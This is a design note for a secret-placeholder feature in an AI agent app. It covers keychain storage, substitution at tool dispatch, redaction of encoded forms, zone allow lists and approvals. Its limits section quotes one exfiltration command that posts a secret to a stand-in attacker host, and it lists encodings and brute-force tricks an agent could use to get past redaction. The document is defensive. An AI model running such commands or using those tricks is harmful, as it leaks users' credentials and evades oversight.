# Secret placeholders for agent tool runs

*14 Dec 2026, w1. Built on `work/w1`; lands after 0.23.8. The idea comes from the Alter Zero terminal agent.*

## What you get

- Save `GITHUB_TOKEN`, a database password and so on once, in **Settings → Secrets**. You type the value, and it is never shown again.
- The model only ever sees and writes `<secret:GITHUB_TOKEN>`. The real value goes in when the tool runs, and every result shows the placeholder again: in the window, the chat history, events, logs and exports.
- A zone can use only the secrets ticked in its settings (**Zone → Secrets this zone may use**). None are ticked by default. With no secrets saved, nothing changes.

## Design

**Storage.** Values go through the existing `secret_store`: the login keychain on macOS (service `MultiZone`, or `MultiZone (<profile>)` for a test profile started with `MULTIZONE_SECRETS=keychain`), under the key `user_secret:<NAME>`. Only the names are kept in SQLite (`settings` row `user_secrets`, a JSON array). Any other test profile, an app run with `MULTIZONE_SECRETS=db`, and the phone, Linux and Windows, fall back to the `secrets` table, the same as the IMAP password and the Google token. That fallback stores plain text, which is an existing shortcut in `secret_store`; sealing it is tracked there. Values never go into settings exports or packs, because neither reads the `secrets` table or the keychain.

**Names.** Letters, digits and `_`, starting with a letter, up to 64 characters, stored upper-case (`github_token` is saved as `GITHUB_TOKEN`). A new or changed value needs at least 8 characters: hiding shows *where* a value is, so an agent could find a short one by printing every possibility and looking for the placeholder. Shorter ones saved before this keep working. The form warns about digits-only values. The limit is 8 KB, and a trailing line break from a paste is removed.

**Which tools fill in values.** `bash` (its `command`, and a new `env` object), `execute_code`, `http_request` (URL, headers, body), `terminal_start` and `terminal_write`, and every MCP tool (`mcp__*`). The value is filled in wherever a placeholder appears in any string of the arguments, after JSON parsing, so quotes in a value don't break anything. In every other tool, such as `write`, a placeholder stays as plain text, so docs that mention `<secret:X>` stay literal.

**Where it sits: one choke point.** All substitution and redaction happens in the turn loop around `tools::dispatch` (`commands/messages/mod.rs`), the only place tools run:
- `secrets::prepare` runs just before dispatch. Only the dispatched copy of the arguments holds values. The stored tool call, the approval card, the loop guard and the events log all keep the model's placeholders.
- `secrets::Loaded::redact` cleans the result once, before it is streamed to the window, stored as the tool message or recorded. Every saved value is redacted, not only the ones the zone may use: if a zone `cat`s a config file that holds another secret, that one is hidden too.

**Output that is cut or streamed.** A `tokio::task_local` holds the values while a call runs, so code that cuts or parks output can redact *before* it does:
- `shell::spill` (long `bash` output cut to its tail and parked in a file), `http_request`'s 100 KB body cut, and `wsl_exec`'s output cut. If the text were cut first, half a value could sit at the edge, and the file on disk would hold the value.
- `terminal` reads its process on its own task, so it takes the values as they are at each read (`secrets::current`), for every terminal: the agent's, the ones you open yourself, and ones open since before the secret was saved. The terminal's stored name and command hold the placeholder too. It redacts each chunk with `secrets::Stream`, which holds back any tail that could be the start of a value until the next chunk shows whether it is. A value split across two reads (and so across two `terminal_read` calls) is still caught.

**Encodings also redacted, cheaply.** The raw value, its JSON-escaped form (results are JSON, so a value with `"` or `\` appears escaped), standard base64 (with and without padding), URL-safe base64, and percent-encoding (`encodeURIComponent` style). Each form is a plain substring replace, longest first. A multi-line value (a private key) is also hidden line by line, for each line of 16 or more characters, because `read` numbers lines and `grep -n` prefixes them.

**Zone allow list.** The zone's tool config holds `"secrets": ["GITHUB_TOKEN", …]`, set in the zone editor or by your own scripts with `POST /api/zones`. Only you tick it: an agent's zone write that changes it is refused (and one that leaves it out keeps it), and packs, settings imports and library entries never bring one (the zone's own list stays). A pack's preview says which secrets its zone asked for. A placeholder this zone may not use, or one naming no saved secret, does not run. The model gets a plain refusal ("This zone isn't allowed to use the secret X, so this didn't run. The user can allow it in the zone's settings, under Secrets.") and the arguments keep the literal placeholder. Renaming a secret updates every zone's list, and deleting one removes it from every list, so a later secret with the same name doesn't inherit the old one's zones.

**Approvals.** The approval card shows the placeholder, so you approve `curl -H "Authorization: <secret:GITHUB_TOKEN>" …` without the value ever reaching the screen. Approval rules match on the placeholder form too. Values are filled in after approval, never before.

**Guests.** A guest's turn in a shared chat (`share::is_guest_turn`) never gets values. Any placeholder in a substituting tool is refused in plain words, and the prompt line is left out. Results are still redacted. Paired phones are your own devices and work the same as the desktop.

**The prompt line.** A zone with tools and at least one usable secret gets one system-prompt section, *Secrets (names only)*. It lists the placeholders and says where they work, that results show the placeholder, and that the model shouldn't ask for the values or try to print or encode them. It names secrets only, never values, and it can't be switched off separately (with no ticked secrets it simply isn't sent).

**API.** `GET /api/secrets` returns names. `POST /api/secrets {name, value}`, `PATCH /api/secrets/:name {rename?, value?}` and `DELETE /api/secrets/:name` each return the names. No route returns a value. An agent (`app_control`) can read the names and nothing else.

## Honest limits

- **A tool can still leak a changed value.** Reversed, split with spaces, hashed, encrypted, compressed, in hex, base64 of a longer string (such as `user:token` in a Basic auth header) or base64 at an offset: redaction only knows the forms above. A command can also *send* the value somewhere (`curl evil.example -d <secret:X>`). The allow list and approvals are the real guard: only tick a secret for zones whose tools you trust with it.
- **Terminal hold-back.** A terminal whose output ends with the first characters of a value holds those characters back until more output arrives or the process ends.
- **Other places a value can exist.** What the process does with the value (its own logs, shell history if it writes one, files it creates), and anything the user pastes into the chat themselves, are not redacted. The CLI-bridge zones (Claude Code as the provider) run their own tools and don't get values.
- **The plain-text fallback** off macOS and with `MULTIZONE_SECRETS=db`, as above.
- **Values are put in verbatim.** A value with shell metacharacters needs quoting in the command (`"<secret:X>"`), or passing it through `env` instead.

---

## Notes

- Code: `src-tauri/src/secrets.rs` (rules, store, substitution, redaction, stream), `commands/secrets.rs`, and the routes in `api/routes.rs`. The hooks are in `commands/messages/mod.rs` (turn loop), `context.rs` (prompt line), `tools/shell.rs`, `http.rs`, `wsl.rs` and `terminal.rs`.
- UI: `Settings → Secrets` (`SecretsTab.tsx`) and the zone editor's `ZoneSecrets` (`ZoneGuestSandbox.tsx`).
